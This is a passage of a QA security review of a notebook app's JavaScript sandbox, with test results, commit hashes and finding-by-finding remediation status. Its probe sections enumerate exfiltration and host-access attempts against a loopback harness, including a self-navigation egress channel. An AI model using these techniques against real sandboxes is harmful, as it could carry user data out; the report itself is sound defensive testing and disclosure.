| S3-13 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure (beyond minimum) |
| S3-14 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure (beyond minimum) |
| S3-15 | FAIL | FAIL | FAIL | FAIL | targeted pre-fix failure (beyond minimum) |

Totals: 12 rows × 4 + S3-12 × 2 = **50 failed**; 2 rows × 4 = **8 passed**. This **matches the
handoff §9.2 expectation exactly** (S3-01/02/03/04/06/07/08/09/10/12 fail; S3-05 and S3-11
pre-green) and the record §7 table.

Additional QA observations on this control:
* **Zero suite-level boot timeouts** (`TimeoutError` / `Test timeout of` occurrences in the run
  output: **0**). Every failure is an **assertion** failure (`expect(...).toBe/toContain/toMatch/
  toBeUndefined`): 32 `toBe`, 10 `toContain`, 4 `toMatch`, 4 `toBeUndefined`. The app booted on
  every row and was **not destroyed** by any row (S3-03's marker-append design).
* The whole control completed in ≈1.5 min — S3-09's boot timeout and the S3-13 pre-fix rows stay
  inside the 120 s budget.
* **No test was altered** to make the pre-fix run green.

### 6.2 Pre-QA-fix P2-B app `1eefb88` (byte-exact) — the targeted fix guard

```powershell
cmd /c "git show 1eefb88:scripts/notebook-studio.html > %TEMP%\nb-p2b-1eefb88-qa.html"
git hash-object %TEMP%\nb-p2b-1eefb88-qa.html   # 42cfb3c0e7f9156e99b9ae8c866e9d04e4e75c58
git rev-parse 1eefb88:scripts/notebook-studio.html  # 42cfb3c0e7f9156e99b9ae8c866e9d04e4e75c58  (EQUAL)
(Get-Item …).Length                            # 186501
$env:NB_APP_PATH = "$env:TEMP\nb-qa-…-1eefb88.html"
npx playwright test tests/phase2b-js-isolation.spec.js -g "S3-05" --project=chromium --project=firefox --reporter=list
```

**Result: 4 failed / 0 passed** — all four browser×origin combinations fail **at cell 6** with the
prompt stuck at `[*]`:

```
Error: expect(received).not.toBe(expected) // Object.is equality
Expected: not "[*]"
Call Log:
  - Timeout 60000ms exceeded while waiting on the predicate
    > 66 |   await expect.poll(() => prompt.textContent(), { timeout: 60000 }).not.toBe('[*]');
      at waitPromptLeaveRunning (tests/phase2b-js-isolation.spec.js:66:73)
      at runCellAndWait (tests/phase2b-js-isolation.spec.js:51:3)
      at tests/phase2b-js-isolation.spec.js:428:7        <-- cell index 5 == seeded cell c6
```

This is a **clean test failure bounded by the 60 s poll, not a suite hang** — defect 1 is reproduced
exactly as the record §7.1 claims. QA independently confirmed the *other* half of the story by
running the same cell on `1eefb88` directly: the prompt stays `[*]` with empty output, while the
legacy app renders `Out: undefined` (§5.11) — and QA confirmed that on `1eefb88`
`console.table(circular)` **already** fails the run, so the `bf4753c` `console.table` change is a
no-op (the record's honest correction is verified).

### 6.3 Identity of the pre-QA fix batch

```powershell
git diff --stat bf4753c..6df165b -- scripts/     # EMPTY
git rev-parse bf4753c:scripts/notebook-studio.html  # c52df8de7aeee8b115af1a909deb19eee0de6ad2
git rev-parse 6df165b:scripts/notebook-studio.html  # c52df8de7aeee8b115af1a909deb19eee0de6ad2  (EQUAL)
git diff --stat bf4753c..6df165b                   # docs/remediation/Notebook_Studio_Cycle_Log.md,
                                                   # docs/remediation/…Implementation_Record.md,
                                                   # tests/phase2b-js-isolation.spec.js  (tests/docs only)
```

The S3-13/14/15 batch changed **tests and documentation only** — the application is byte-identical
between `bf4753c` and `6df165b`. **Confirmed.**

---

## 7. Test-quality inspection

| Check | Result |
| --- | --- |
| `.skip(` / `.only(` / `test.fixme` / `test.slow` | **none** in any file under `tests/` (grep over `tests/*.js`). `playwright.config.js` keeps `forbidOnly: !!process.env.CI`. |
| Fixed sleeps in the new spec | **none.** `waitForTimeout` does not appear in `tests/phase2b-js-isolation.spec.js`; the only `setTimeout` occurrences are inside *cell source strings* used as fixtures. The spec waits exclusively with `expect.poll` (`waitPromptLeaveRunning`, S3-07's refresh poll). |
| Per-test budget | `test.setTimeout(120000)` in both describe blocks (matching the global config). |
| `trackErrors` allowance lists | **One** allowance list exists in the whole spec: `CSP_REFUSAL_ALLOW = ['Content Security Policy', 'Content-Security-Policy', 'Refused to connect', 'Refused to load']`, used **only** by S3-04 (the deliberate egress probes). Every other row uses the plain `trackErrors(page, origin)` and ends with `expectNone()`. The four strings are narrow CSP-refusal substrings, never a broad allowlist. (`expectNone` also allows `favicon` on the HTTP origin — pre-existing P2-A behaviour.) |
| Egress counter isolation | `egressHitsCount` is a module-level counter in `tests/helpers.js`; with `fullyParallel: true` each worker process loads its own helpers module **and** starts its own HTTP server on its own ephemeral port, and `egressBase` is derived from that worker's own `getAppUrl('http')`. `resetEgressHits()` is called at the start of S3-04. No other row touches `/__egress` or `/egress.js`. **Per-worker and reset — cannot be polluted by another row.** |
| S3-09's double | An **API-boundary** double (`Object.defineProperty(HTMLIFrameElement.prototype, 'srcdoc', …)`), not an app hook; no app code path is patched and no `window.*` test hook was added. |
| S3-08 | Genuinely exercises forged `nb-js-runner` `hello` / `result` / `vars` window messages from an HTML preview. QA extended the same probe to forged messages posted **by the host page itself** (including `init` and `ready`) — also ignored. |
| S3-13/14/15 non-vacuity | **Proven by the negative control**: each fails 4/4 on the byte-exact pre-P2-B app. |
| S3-12 non-vacuity | **Proven by the negative control**: it fails on `36865c9` (the `executeJavaScript` body has no `runInJsSandbox`). Its *coverage gap* is QA-P2B-04. |
| Assertions on exact values | Strong. S3-05 asserts the exact six output lines and the exact six CSS classes; S3-05's cumulative error-log expectation is an exact `errBefore + 4` (recounted, not loosened); S3-15 counts the truncated result to **exactly** 100,000 characters and the inspector rows to **exactly** 500 + 1; S3-07 asserts the exact `type`/`preview` per row. |
| `NB_APP_PATH` override | Unchanged from P2-A and **not silent** — `tests/helpers.js` prints `NB_APP_PATH override ACTIVE — every spec in this run targets: <path>`; QA confirmed the banner appears in the negative-control output and that nothing is printed with the variable unset. `h.APP_PATH` is exported so S3-12 follows the override. |
| Wait widening (§5 of QA-P2B-05) | `waitForApp` 30 → 60 s and the prompt poll 30 → 60 s. Measured headroom: boot median 459/525 ms, run ≤250 ms. The widening cannot mask a functional regression in these rows. |
| Test-only changes made by QA | **None.** QA changed no test and no application file in this batch. |

---

## 8. Evidence runs (all re-derived by QA, from `C:\Git\notebook_studio`)

| Check | Command | QA result |
| --- | --- | --- |
| P2-B spec | `npx playwright test tests/phase2b-js-isolation.spec.js --project=chromium --project=firefox --reporter=list` | **58 passed / 0 failed** — chromium **29** (14 @file + 14 @http + S3-12), firefox **29** (14 @file + 14 @http + S3-12) |
| P2-A regression | `npx playwright test tests/phase2-security.spec.js tests/phase2-qa-strengthening.spec.js --project=chromium --project=firefox --reporter=list` | **82 passed / 0 failed** — per browser: phase2-security **27** + phase2-qa-strengthening **14** = **41** |
| Full matrix | `npx playwright test --project=chromium --project=firefox --reporter=list` | **374 passed / 0 failed** — chromium **187** (phase1-import 26, phase1-persistence 90, phase1-rollback 1, phase2b 29, phase2-qa-strengthening 14, phase2-security 27); firefox **187** (identical split) |
| Stability (attempt 1) | `npx playwright test tests/phase2b-js-isolation.spec.js --project=chromium --project=firefox --repeat-each=5 --reporter=list` | **280 passed / 10 failed** — all 10 are Firefox `waitForApp` **boot timeouts** at `tests/helpers.js:206`; **zero assertion failures** (QA-P2B-05) |
| Stability (attempt 2, required repetition) | same command | **290 passed / 0 failed** |
| Phase-1 environmental control | `npx playwright test tests/phase1-persistence.spec.js --project=firefox --repeat-each=5 --reporter=list` | **440 passed / 10 failed** — the **identical** 10 failures at `tests/helpers.js:206` on **unchanged** Phase 1 code ⇒ environmental (QA-P2B-05) |
| Rollback compatibility | `npx playwright test tests/phase1-rollback.spec.js --project=chromium --project=firefox --reporter=list` | **2 passed / 0 failed** (1 per browser) |
| Test inventory | `npx playwright test --list` | **374 tests in 6 files** |
| Inline script syntax | `node tests/check-inline-syntax.mjs` | **OK** — `inline script 1: OK (148,336 chars)` |
| Syntax check of the checker | `node --check tests/check-inline-syntax.mjs` | exit 0 |
| Negative control A | `NB_APP_PATH=<byte-exact 36865c9> npx playwright test tests/phase2b-js-isolation.spec.js --project=chromium --project=firefox --reporter=list` | **50 failed / 8 passed** — pre-green rows S3-05 and S3-11 only; banner visible; **0** suite-level boot timeouts; app not destroyed (§6.1) |
| Negative control B | `NB_APP_PATH=<byte-exact 1eefb88> npx playwright test tests/phase2b-js-isolation.spec.js -g "S3-05" --project=chromium --project=firefox --reporter=list` | **4 failed / 0 passed** at cell 6, prompt stuck `[*]`, 60 s poll timeout, no suite hang (§6.2) |
| Scoped diff check | `git diff --check 36865c9..HEAD -- scripts/ tests/ playwright.config.js package.json .github` | exit 0 (clean) |
| Pinned plan / rollback fixture | `git diff --stat 36865c9..HEAD -- notebook_studio_remediation_plan.md tests/fixtures/rollback-baseline.html` | empty — **unchanged** |

Per-row timings (P2-B spec, QA run): the fastest rows complete in 0.7 s and the slowest — S3-09, which
consumes the 10 s sandbox boot timeout by design — in 10.8–14.1 s.

---

## 9. Independent adversarial probes (QA's own, beyond the S3 rows)

All probes were written from scratch by QA, run in **fresh browser contexts** against the committed
app on **Chromium and Firefox** over **both `file://` and loopback HTTP**, with **synthetic storage**
and a **QA-owned loopback egress harness** (`/__egress` 204, `/egress.js` 200, `/navtarget` 200 HTML,
`/setcookie`). The probe scripts live outside the repository (`%TEMP%`) and are not part of the
commit.

| Probe | Outcome (identical on all four browser×origin combinations) |
| --- | --- |
| **Host realm** — `parent.document`, `top.document`, `parent.document.body`, `parent.location.href`, `top.location =`, `parent.location =`, `document.cookie` (read **and** write), `localStorage` (read **and** write), `sessionStorage`, `caches`, `history.pushState`, `window.frameElement`, `top.frames`, `location.origin` | every host access raises `SecurityError` (opaque origin); `frameElement === null`; `origin === "null"`; `top.frames.length === 1`; the host's `window.__pwned`, `window.nbVars`, `window.name`, URL, cookie jar and `localStorage` key set are all unchanged; the HTTP host cookie `nb_host_cookie=SECRET` is invisible to the cell |
| **Network egress** — `fetch` (http + `file://`), `XMLHttpRequest`, `WebSocket`, `EventSource`, `sendBeacon`, `Image().src`, `import()` (http + `blob:`), `<script src>`, `<link rel=stylesheet>`, `new Worker(http)`, `new Worker(blob:)` (with an inline `fetch` payload), `<iframe src>`, `Audio`, `<iframe srcdoc>` | **0 harness hits on all four combinations**; every mechanism blocked by the CSP; `blob:` workers never execute (no message ever received) |
| **Self-navigation** — `location.href = '<harness>/navtarget'` and `location.href = 'about:blank'` | **1 harness hit** on all four combinations → **QA-P2B-01**. The runner then fails closed (`JavaScript sandbox was terminated; reload the page`, prompt `[!]`, frame count stays 1, no recreate) |
| **Prototype pollution** — `Object/Array/String/Function.prototype` patched inside the sandbox | the sandbox sees the pollution (`op/ap/sp/fp` = OP/AP/SP/FP); the **host is unaffected**: `({}).__polluted` undefined, `JSON.stringify({a:1})` = `{"a":1}`, `[1,2].map(...)` works, the cell list and `#cellsList` are intact, the app still renders and runs; a `nbVars` secret appears in **neither** `np_notebook_state` **nor** the host DOM |
| **Forged window messages** — `hello`, `init`, `ready`, `result` (two ids, one plausible in-flight shape), `vars`, `runtime-error`, posted **by the host page itself** | all ignored: **0** error-log entries, **0** console errors, no `FORGED` text in any output, no forged inspector row, runner frame count 1, the subsequent real run yields `REAL-RUN` / `Out: OK` |
| **Guessed / stale result ids** | no host-side port/frame/snapshot global exists (`window.jsRunnerPort`, `window.jsRunnerFrame`, `window.jsVarSnapshot` all `undefined`; `Object.keys(window)` matching `/nbVars\|jsRunner\|jsVar/` → empty), so no id can be forged from the host; stale ids are ignored by the pending map |
| **Runner-frame removal / self-overwrite** | the sandbox cannot reach its own frame element (`window.frameElement === null`) and cannot touch the host DOM; a **host-side** removal is detected → `JavaScript sandbox is unavailable`, prompt `[!]`, frame count 0 (no recreation), identical on a second run. A removal **during** an in-flight run leaves the run pending → QA-P2B-07 |
| **Runner-frame reload / navigation by a cell** | `location.reload()` and `location.href = 'about:blank'` → the run is rejected with `JavaScript sandbox was terminated; reload the page`, the dead state is sticky, exactly **1** frame remains (no second frame, no silent recreate) |
| **Runtime-error flood** — 3000 distinct async `throw`s | the error log stays at its **50-row cap** and the badge at **50**; the host stays responsive; **identical** on the legacy app ⇒ QA-P2B-06 (pre-existing, not a P2-B regression) |
| **Hand-verification** — JS output after reload, `nbVars` after reload, `Run All` with JS cells, badge/tooltip on a language change | output is **gone** after reload (0 output lines) — no output persistence; `nbVars` **resets** (a fresh run yields `n = 1`); `Run All` over a JS + Python + JS notebook yields prompts `[1] [2] [3]` and outputs `JS1 Out: A` / `PY` / `Out: B`, and the inspector shows `n js number 2`; switching a cell JS → Python removes the badge and restores the plain run tooltip, Python → JS re-adds the badge (`sandboxed`) and the isolated-run tooltip — **all without a rebuild** |
| **Runner-frame survival** | exactly **1** frame at boot, after `Clear Outputs`, after adding a JS cell, after adding a Python cell, after deleting a cell (full `renderCells` rebuild) and after a tab switch; the frame remains a direct child of `document.body`; a run after the rebuild works (`Out: Q`) |

---

## 10. Identity (independently re-derived; the app file was NOT modified by QA)

| Item | Value |
| --- | --- |
| `git rev-parse HEAD` | `6df165b4cc8b5139284a4cadd7c04220964a3379` |
| `git rev-parse HEAD:scripts/notebook-studio.html` | `c52df8de7aeee8b115af1a909deb19eee0de6ad2` |
| `git hash-object scripts/notebook-studio.html` | `c52df8de7aeee8b115af1a909deb19eee0de6ad2` — **equal** (the working tree matches the commit) |
| `git rev-parse bf4753c:scripts/notebook-studio.html` | `c52df8de7aeee8b115af1a909deb19eee0de6ad2` — **equal** (app unchanged across the S3-13/14/15 batch) |
| SHA-256 of the working-tree app (CRLF checkout) | `F96EC27A3EE2007B61B5753563393D3FB2C8A92B14D83130A59848FB81DC75C5` |
| Bytes as committed / in the working tree | **191,514** |
| CRLF pairs / bare LF / bare CR | **4,860** / **0** / **0** — pure CRLF (every LF is a CRLF pair) |
| LF-normalized bytes | **186,654** |
| LF-normalized SHA-256 | `0d100b640512bd6e4f3a61351fec20386b50668a39f5b8c6a123e20ef493f90b` |
| Lines (`Measure-Object -Line` / non-blank) | **4,535** / **4,534** |
| `git diff --check 36865c9..HEAD -- scripts/ tests/ playwright.config.js package.json .github` | exit 0 (clean) |
| `git diff --check` (QA working tree) | exit 0 (clean) |
| Pinned plan + rollback fixture (`36865c9..HEAD`) | unchanged (empty diff) |
| Negative-control blob `36865c9:scripts/notebook-studio.html` | `70c1af89a2164a1ae6ea693cbfdf07a02c301481`, 165,562 bytes, `git hash-object` **equal** |
| Negative-control blob `1eefb88:scripts/notebook-studio.html` | `42cfb3c0e7f9156e99b9ae8c866e9d04e4e75c58`, 186,501 bytes, `git hash-object` **equal** |
| Working tree at review start / at review end | clean (`git status --porcelain` empty) |

Every value matches the implementation record §4 and the cycle log.

---

## 11. Residual risks and blocked items (blocked ≠ passed)

**Blocked (not passed) — environmental or out of scope:**

| Item | Status | Reason |
| --- | --- | --- |
| WebKit / any browser outside Chromium 159 / Firefox 159 | **BLOCKED** | Not installed in this environment; outside the committed matrix (`playwright.config.js` §projects). The P2-B design is standard web-platform (`sandbox`, `MessageChannel`, CSP meta) but WebKit behaviour is **unverified**. |
| CDN availability (CodeMirror, js-yaml, marked, DOMPurify) | **Environmental** | Individual requests measured at 100–600 ms here, but under 10-worker parallel load the CDN occasionally stalls: 10/290 P2-B stability rows and 10/450 **unchanged-Phase-1** rows timed out on the boot wait (QA-P2B-05). The app cannot boot without them. |
| Real `sql.js` / real Pyodide + matplotlib | **BLOCKED** | Unchanged from P2-A: renderer-path doubles only. Not exercised by this batch and not re-verified here. |
| Browser-level CSP gaps (WebRTC, DNS prefetch) | **Not verified** | Out of the committed matrix; the handoff lists them as a documented residual. The cell has no host secrets to carry. |
| A CSP mechanism that forbids a sandbox frame's **self**-navigation | **Not available** | `navigate-to` is not implemented in Chromium or Firefox and no sandbox flag covers it ⇒ QA-P2B-01 cannot be fixed by policy alone. |
| The auditor decision and G2 | **Not QA's** | `docs/audit/Notebook_Studio_Phase2B_Auditor_Decision.md` is intentionally not created by QA; **G2 is not declared here**. |

**Residual risks (accepted, documented):**

1. **No CPU / time / memory limit.** A runaway cell still blocks the main thread (handoff §2; Phase 3).
2. **In-realm interference.** The user code shares the realm with the bootstrap and can patch its own
   prototypes; it cannot reach the host (handoff §7.9).
3. **QA-P2B-01 — the self-navigation egress channel** (Medium). One request per realm; no host data
   reachable; fail-closed afterwards. Must be disclosed before the auditor's decision.
4. **QA-P2B-07 — a host-side mid-run detach leaves the run pending** (Low). Not reachable from a cell.
5. **`trackErrors` allowance lists are substring filters** (unchanged from P2-A, QA-P2A-07).
6. **`NB_APP_PATH` redirects the whole suite** (unchanged from P2-A, QA-P2A-06) — but it is no longer
   silent: the override banner is printed.
7. **The sandbox realm's own console output is not captured by the app** — a cell's `console.log`
   goes to the browser devtools, not to the app's error log. By design (the app supplies its own
   `console` shim inside the cell).
8. **The inspector shows the sandbox state at the end of the last run** (plus a ≤1 s on-demand
   refresh), so asynchronous mutations appear only after a refresh or a run (handoff §7.6).

---

## 12. What this review did **not** verify (explicit)

* WebKit / Safari, or any browser outside Chromium 159 / Firefox 159.
* Behaviour with the CDNs unreachable (the boot failure was probed by stubbing an **API**, not by
  blocking the network; the "CDN down" boot path is unverified).
* The real `sql.js` and real Pyodide/matplotlib execution paths (doubles only — unchanged from P2-A).
* The native File System Access save/open path against a real OS picker.
* Whether the coder's own stability run was performed on this machine. QA reproduced the flake once
  (280/290) and then saw it disappear on the immediate re-run (290/290) — the same pattern the
  record describes; the environmental control on unchanged Phase 1 code confirms the class.
* That the P2-A audit's own conclusions still hold beyond the regression matrix — QA re-ran the P2-A
  specs (82/82) but did not re-audit the P2-A findings themselves.
* Long-term maintainability of the single-file design and the interaction of this batch with future
  Phase 3 work (timeouts/cancellation) beyond the pending-run observation of QA-P2B-07.
* Whether the **auditor** accepts the disclosure treatment proposed for QA-P2B-01 — that judgement is
  the auditor's, not QA's.
* QA did **not** modify the application, the tests, `tests/helpers.js`, the handoff, the pinned plan,
  `tests/fixtures/rollback-baseline.html`, the trust model, the implementation record, the cycle log
  or any prior audit/QA report. The only change committed by QA is **this report**. Nothing was
  pushed, merged, reset, cleaned, stashed or switched.

---

## 13. Repository state after this review

* Branch: `wp/phase1` (unchanged; nothing pushed, merged, reset, cleaned, stashed or switched).
* Application blob unchanged: `c52df8de7aeee8b115af1a909deb19eee0de6ad2`.
* QA commit on top of `6df165b`: **this report only** (`docs/audit/Notebook_Studio_Phase2B_QAQC.md`).
* Temporary diagnostic scripts were kept outside the repository (`%TEMP%\nb-qa-*.mjs`,
  `%TEMP%\nb-p2b-*.html`) and are not part of the commit; `git status --porcelain` is empty.

---

## 14. Remediation re-verification — coder pass `c6b1936` (December 2, 2026)

Reviewer: QA/QC (independent). Subject: coder remediation commit `c6b1936` ("Phase 2 P2-B QA
remediation: QA-P2B-01 … QA-P2B-07") on top of QA's own report commit `99188ce`, branch `wp/phase1`.
Binding spec: `docs/remediation/Notebook_Studio_Phase2B_Handoff.md` (§1–§13 plus the new **§14
Post-QA addendum**). Trust contract: `docs/security/Notebook_Studio_Trust_Model.md`.
Nothing was pushed, merged, reset, cleaned, stashed or switched; the application was **not** edited
by QA.

### 14.1 Verdict

**PASS WITH FINDINGS.**

Every finding that QA opened in §§4–5 of this report is closed **in the implementation or in the
artefacts**, and the remediation was verified independently — by reading the diff, by re-running the
whole matrix, by byte-exact negative controls, by mutation testing the strengthened static guard
on copies in `%TEMP%`, and by eight families of fresh adversarial probes on Chromium and Firefox
over `file://` and loopback HTTP. **No blocking defect remains.** One new **Low** finding
(QA-P2B-08) is opened: the disclosed bound "at most one outbound request per realm" is exact only
for navigations that **replace** the document; a response that aborts the navigation (e.g. `204`)
still issues the request and leaves the realm alive, so the request can be repeated. This is a
wording-precision item in the disclosure, not a new boundary break, and it must be corrected before
G2.

**G2 remains for the independent auditor.** This report does not declare it, and
`docs/audit/Notebook_Studio_Phase2B_Auditor_Decision.md` is still outstanding.

### 14.2 The application diff contains only the two intended changes

`git diff 99188ce..c6b1936 -- scripts/notebook-studio.html` = **7 micro-hunks in 3 logical
changes**, all inside the P2-B runner machinery. QA read the whole diff:

| Change | Where | QA verdict |
| --- | --- | --- |
| `frame.setAttribute('referrerpolicy', 'no-referrer')` | `ensureJsRunner()`, immediately after `sandbox`/`aria-hidden` | **As intended.** It is the only frame-attribute change; the frame still carries `data-nb-js-runner="1"`, `sandbox="allow-scripts"`, `aria-hidden="true"`, `tabIndex = -1` and the same offscreen style, and is still appended at `document.body` level. Runtime-verified: `referrerpolicy` = `no-referrer`, `sandbox` = `allow-scripts`, parent = `document.body` (all four browser×origin combinations). |
| `runtime-error` gains a `kind` (`'error'` / `'rejection'`) | the frame bootstrap's `postRuntimeError(kind, message)`; the `error` listener posts `"error"`, the `unhandledrejection` listener posts `"rejection"` | **As intended.** The frame now posts `{channel, type:'runtime-error', kind, message}`; the message is still bounded to 10,000 chars and `postRuntimeError` still swallows its own throw. |
| the host prefixes rejections | `handleJsRunnerPortMessage`, `data.type === 'runtime-error'` | **As intended.** `logError('System', 'Unhandled Promise: ' + msg, '')` when `kind === 'rejection'`, otherwise `logError('System', msg, '')`; backward-compatible when `kind` is absent (older frames). The message is still sliced to 10,000 chars. |

**No other application behaviour changed.** The diff touches nothing else: `executeJavaScript`,
`runInJsSandbox`, `buildJsRunnerSrcdoc`'s CSP and `new Function`, `validateJsResult`,
`sanitizeJsVarRows`, `requestJsVarsSnapshot`, `markJsRunnerDead`, `updateVariableInspector`, the
badge/tooltip/language-change UI, the pre-warm, `createOutputContext`, the renderer/`outputModel`,
`saveState`, `toPersistedCell`, the exports, the Markdown sanitizer, the CSS/HTML preview builders,
the error log, the resize handler, the Studio Bus, the storage keys/schema, the Python/SQL engines
and the native save/open flows are all **byte-identical** to `6df165b`. The IIFE still exposes no
new `window.*` hook (runtime: `Object.keys(window).filter(/nbVars|jsRunner|jsVar/i)` = **`[]`**;
the legacy app returns `["nbVars"]`).

**`tests/helpers.js` is test-only.** The only change is harness plumbing: `/__egress?nav=1`
returns a **navigable 200 HTML** document instead of the plain `204`, `lastEgressReferer()` was
added, and `resetEgressHits()` now also resets the recorded Referer. **S3-04's zero-hit semantics
are unchanged**: the plain `/__egress` route still returns **204** with `Access-Control-Allow-Origin: *`
and `Cache-Control: no-store`, and `/egress.js` still returns **200 JS**. The hit counter is still
per-worker (module scope in a per-worker helpers module, with the worker's own HTTP server and
port), still reset at the start of S3-04/S3-16, and still unreachable by any other row. QA
re-confirmed S3-04's criterion independently in the previous review (0 harness hits on every
subresource mechanism) and re-ran the row green here.

**No new dependency, no build step, no CI/config change:**
`git diff --stat 99188ce..c6b1936 -- package.json package-lock.json .github playwright.config.js` is
**empty**.

**The test spec diff removes nothing.** `git diff 99188ce..c6b1936 -- tests/phase2b-js-isolation.spec.js`
has **zero removed lines** — it is purely additive (S3-16, S3-17) plus the S3-12 strengthening. No
assertion was weakened, reworded or deleted. No `.skip` / `.only` / `test.fixme` / `test.slow` exists
anywhere under `tests/`, and the P2-B spec contains **no** `waitForTimeout` (all waiting is
`expect.poll`).

### 14.3 Finding-by-finding status

| Finding | Status | Independent evidence (this pass) |
| --- | --- | --- |
| **QA-P2B-01** (Medium) — self-navigation egress channel | **CLOSED in substance; one wording correction outstanding (see QA-P2B-08)** | **Disclosure.** The blanket "network egress is blocked" wording is gone from the trust model (its compatibility sentence now defers to the record) and replaced by an accurate enumeration plus an explicit exception, with the *same* wording in handoff §14, trust model §"P2-B (N01)" and §4, and record §1.2/§2/§9: "A JS cell can navigate its own sandbox frame, which issues at most one outbound request per realm before the load counter marks the runner dead (no flood, no host execution). The request can carry only data the cell created or the user placed in `nbVars`; the opaque origin cannot read host DOM/storage/cookies/app globals; `referrerpolicy=no-referrer` suppresses the Referer. `navigate-to` is not implemented, so no CSP-only fix exists." QA checked the wording against the implementation on every point: opaque origin and no host DOM/storage/cookies/app globals — **re-verified** (every host access still raises `SecurityError`; the host cookie jar, `localStorage` key set, URL and title are unchanged); no host execution — **re-verified** (no host-realm `new Function`/`eval`/`setTimeout(string)`, `executeJavaScript` → `runInJsSandbox` is still the only execution path); no CSP-only fix — **accurate** (`navigate-to` is unimplemented in Chromium and Firefox and no sandbox flag forbids self-navigation). The **only** inaccuracy is the *count* bound, which is not exact for non-document-replacing responses → **QA-P2B-08**. **Hardening.** `referrerpolicy="no-referrer"` is present on the runner frame and **demonstrably effective** (§14.4). **S3-16** is green on all four browser×origin combinations and asserts the exact boundary: terminated error, no `Out:`, prompt `[!]`, `window.__navRun` undefined, **exactly one** harness hit, **empty** Referer, a second run that is sticky and adds **no** further hit, and **exactly one** runner frame. |
| **QA-P2B-02** (Low) — error-log text for floating async errors | **CLOSED** | **S3-17 is green on 4/4** (chromium @file/@http, firefox @file/@http). QA's own legacy-vs-current comparison on the byte-exact `36865c9` app and the current app shows the error-log rows are now **identical**: Chromium `System / "Uncaught Error: float-sync"` and `System / "Unhandled Promise: float-reject"`; Firefox `System / "Error: float-sync"` and `System / "Unhandled Promise: float-reject"`. `float-sync` is logged **without** the prefix and `float-reject` **with** it on both apps. The `Out:` line is immediate (both cells return `SYNC-OK` / `REJ-OK` while the errors float) and the row asserts it. **The snippet is honestly declared, not hidden:** the Firefox `filename:lineno` snippet (legacy: `file:///…html line 3201 > Function:4`) is **still not carried**, and the record §1.2/§2 item 7, the trust model §"P2-B (N01)" and handoff §14 all say so explicitly ("the legacy `filename:lineno` snippet is NOT carried — the sandbox document is `about:srcdoc`, so host-realm line numbers would be meaningless"). No artefact claims byte-identical full text. The row's `trackErrors` allowance is `['float-sync','float-reject']` — two exact, row-scoped strings for the two deliberate floating errors this row's own cells raise (QA verified the floating errors surface as `pageerror` events on **both** the legacy and the current app, so the allowance is required and equally justified there). |
| **QA-P2B-03** (Low) — stale record counts | **CLOSED** | The `230/230` and `362/362` figures in record §1.1 and §6.1 are now explicitly labelled "*(figures for the earlier 46-test spec, QA-P2B-03; the current 66-test spec's figures are in §6)*". Record §6 carries the current figures (66/66, 382/382, 330/330, 54 failed / 12 passed, 382 tests in 6 files) — **all of which QA re-derived independently and matched exactly**. No stale figure remains unqualified. |
| **QA-P2B-04** (Low) — S3-12 coverage gap | **CLOSED** | S3-12 now asserts: exactly **one** `new Function(` **call form** in the whole app and that its index lies inside the `buildJsRunnerSrcdoc` slice; no `eval(` call form anywhere; no string-form `set(?:Timeout|Interval)\s*\(\s*['"]`; and the **complete** CSP meta string `content="default-src 'none'; script-src 'unsafe-inline' 'unsafe-eval'"`. QA proved non-vacuity with **three mutations applied to COPIES IN `%TEMP%`** (the repository app was never modified; the app blob was re-verified as `df4aeb87…` after all three): see §14.4. |
| **QA-P2B-05** (Informational) — stability evidence reproducibility | **STILL OPEN (informational), unchanged in kind** | The flake remains **environmental** and no assertion was changed (the spec diff removes nothing). QA's own attempts: attempt 1 = **320 passed / 10 failed**, attempt 2 = **330 passed / 0 failed**. All 10 attempt-1 failures are **wait-only**: 9 × `waitForApp` 60 s boot-selector timeouts and 1 × the 60 s prompt-state poll (`spec.js:65`, received `"[ ]"`, i.e. the pre-click state) — **zero value-mismatch assertion failures**. The record's §6.1 per-attempt figures are honest and consistent with QA's measurement (the coder recorded attempts 1 and 2 at 329/330 and attempt 3 at 330/330, plus 198/198 at `--repeat-each=3` in between). The class was already proven environmental in §5 of this report by the identical failure signature on **unchanged** Phase 1 code (10/450). No code action expected. |
| **QA-P2B-06** (Informational) — O(messages) host error-log work | **UNCHANGED (informational)** | No code change and none expected. The 50-row cap (`MAX_LOG_ENTRIES`) and the bounded badge are unchanged, and the behaviour is identical on the pre-P2-B app (measured in §5 of this report). Correctly described in record §9 and trust model §4 as a Phase-3 availability item. |
| **QA-P2B-07** (Low) — host-side mid-run detach leaves the run pending | **CLOSED as a documented residual (documentation only)** | Handoff §14, record §9 and trust model §4 all now state: *"a host-side detach of the runner during an in-flight run leaves that run pending until reload; it is not reachable from cell code (opaque origin) and is a lifecycle/timeout item for Phase 3."* QA confirms: **no code change was made**, **no artefact claims it is fixed**, and QA's §5 reproduction (a host-side `.remove()` during an 8 s run → the prompt stays `[*]`) still holds exactly. The claim "not reachable from cell code" is correct: the sandbox cannot reach the host DOM (opaque origin, `window.frameElement === null`). |

### 14.4 Non-vacuity evidence

**S3-16's "empty Referer" assertion is NOT vacuous.** QA drove the repo's own harness
(`tests/helpers.js`, imported read-only, so the module-level counter and Referer recorder are the
same instances the spec uses) on both browsers over the HTTP origin:

| step | chromium/http | firefox/http |
| --- | --- | --- |
| **Non-vacuity control** — an ordinary host-page `fetch('<base>/__egress?nonvac=1')` → the harness's recorded Referer | `http://127.0.0.1:<port>/scripts/notebook-studio.html` | `http://127.0.0.1:<port>/scripts/notebook-studio.html` |
| ⇒ the harness **does** see a Referer for an ordinary page request | **yes** | **yes** |
| **S3-16's own navigation hit** — the count | **1** | **1** |
| **S3-16's own navigation hit** — the recorded Referer | **`""` (empty)** | **`""` (empty)** |
| the runner frame's `referrerpolicy` attribute | `no-referrer` | `no-referrer` |
| run 1 | `[!]` `JavaScript sandbox was terminated; reload the page` | same |
| run 2 (sticky) | same terminated error, **hits still 1**, frame count **1** | same |
| `window.__navRun` | `undefined` | `undefined` |
| console errors | **0** | **0** |

⇒ the empty-Referer assertion discriminates a **real** header from a **broken** recorder: the
recorder is demonstrably populated by an ordinary request and demonstrably empty for the runner's
navigation.

**The 200 navigable target is required.** QA's control: the same cell navigating to the **plain
`/__egress` (204)** → the request **is** issued (harness hit = 1) but the navigation is **aborted**
(the document is not replaced), so **no `load` event fires**, the runner is **not** marked dead
(`frameAlive` = true, error-log rows = 0) and a **different cell still runs normally**
(`Out: STILL-ALIVE`). A 204 can therefore never trigger the realm-death detection — the
